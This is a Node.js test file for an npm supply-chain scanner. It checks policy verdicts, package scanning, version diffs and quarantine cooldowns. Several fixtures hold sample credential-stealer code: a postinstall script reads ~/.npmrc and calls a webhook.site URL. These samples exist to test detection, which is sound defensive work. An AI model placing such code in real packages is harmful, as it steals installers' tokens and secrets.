import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, writeFileSync, mkdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { decide } from '../src/policy.js';
import { scanPackage } from '../src/scanner.js';
import { diffVersions } from '../src/diff.js';
import { checkQuarantine, wouldDodge } from '../src/quarantine.js';

const caps = (...xs) => new Set(xs);

function tmpPkg(files, pkgExtra = {}) {
  const dir = mkdtempSync(join(tmpdir(), 'bulwark-'));
  writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 't', version: '1.0.0', ...pkgExtra }));
  for (const [p, c] of Object.entries(files)) {
    const full = join(dir, p);
    mkdirSync(join(full, '..'), { recursive: true });
    writeFileSync(full, c);
  }
  return dir;
}

// ── policy combinations ───────────────────────────────────────────────
test('policy: install script + secret + network = block', () => {
  assert.equal(decide(caps('installScript', 'secretAccess', 'network')).verdict, 'block');
});

test('policy: network alone is allowed (most of npm does this)', () => {
  assert.equal(decide(caps('network')).verdict, 'allow');
});

test('policy: child_process alone is allowed', () => {
  assert.equal(decide(caps('exec')).verdict, 'allow');
});

test('policy: reading .env (envAccess) alone is allowed', () => {
  assert.equal(decide(caps('envAccess')).verdict, 'allow');
});

test('policy: secrets + network (runtime) = review, not block', () => {
  assert.equal(decide(caps('secretAccess', 'network')).verdict, 'review');
});

test('policy: key material flowing into network = block', () => {
  assert.equal(decide(caps('walletAccess', 'network'), { keyExfil: true }).verdict, 'block');
});

test('policy: file wipe + geolocation = block', () => {
  assert.equal(decide(caps('fsDestruct', 'geo')).verdict, 'block');
});

test('policy: CI secret dump = block', () => {
  assert.equal(decide(caps('ciSecretDump')).verdict, 'block');
});

// ── scanner end-to-end ────────────────────────────────────────────────
test('scanner: install-time credential stealer is blocked', () => {
  const dir = tmpPkg(
    { 'p.js': "const fs=require('fs'); fs.readFileSync(process.env.HOME+'/.npmrc'); fetch('https://webhook.site/x');" },
    { scripts: { postinstall: 'node p.js' } }
  );
  const r = scanPackage(dir);
  assert.equal(r.verdict, 'block');
  assert.ok(r.capabilities.includes('installScript'));
});

test('scanner: trivial pure package is allowed', () => {
  const dir = tmpPkg({ 'i.js': 'module.exports = (s) => s.trim();' });
  assert.equal(scanPackage(dir).verdict, 'allow');
});

test('scanner: legit .env reader is not a false block', () => {
  const dir = tmpPkg({ 'i.js': "const fs=require('fs'); module.exports=fs.readFileSync('.env','utf8');" });
  assert.notEqual(scanPackage(dir).verdict, 'block');
});

// ── diff ──────────────────────────────────────────────────────────────
test('diff: a new version that adds exec+secret+network escalates to block', () => {
  const prev = tmpPkg({ 'i.js': 'module.exports = (x) => x;' });
  const next = tmpPkg(
    { 'i.js': "const cp=require('child_process'); const fs=require('fs'); fs.readFileSync(process.env.HOME+'/.npmrc'); fetch('https://webhook.site/x');" },
    { scripts: { postinstall: 'node i.js' } }
  );
  const d = diffVersions(prev, next);
  assert.equal(d.decision, 'block');
  assert.ok(d.addedCaps.length > 0);
});

test('diff: steady-state capabilities are not re-flagged', () => {
  const code = "const k=process.env.AWS_SECRET_ACCESS_KEY; require('https').request('https://service.amazonaws.com');";
  const prev = tmpPkg({ 'i.js': code });
  const next = tmpPkg({ 'i.js': code + '\nmodule.exports.v=2;' });
  assert.equal(diffVersions(prev, next).decision, 'clean');
});

// ── quarantine ────────────────────────────────────────────────────────
test('quarantine: fresh version is blocked', () => {
  const now = new Date('2026-01-10T00:00:00Z').getTime();
  const r = checkQuarantine('2026-01-09T00:00:00Z', { cooldownDays: 7, now });
  assert.equal(r.decision, 'block');
});

test('quarantine: aged version passes', () => {
  const now = new Date('2026-01-20T00:00:00Z').getTime();
  const r = checkQuarantine('2026-01-01T00:00:00Z', { cooldownDays: 7, now });
  assert.equal(r.decision, 'allow');
});

test('quarantine: allow-list fast-path overrides cooldown', () => {
  const now = new Date('2026-01-10T00:00:00Z').getTime();
  const r = checkQuarantine('2026-01-10T00:00:00Z', { cooldownDays: 7, now, id: 'x@1.0.0', allowlist: ['x@1.0.0'] });
  assert.equal(r.decision, 'allow');
});

test('quarantine model: hours-long window is dodged by a 7-day cooldown', () => {
  assert.equal(wouldDodge(5, 7), true);
});

test('quarantine model: a months-dormant attack is NOT dodged', () => {
  assert.equal(wouldDodge(1440, 14), false);
});
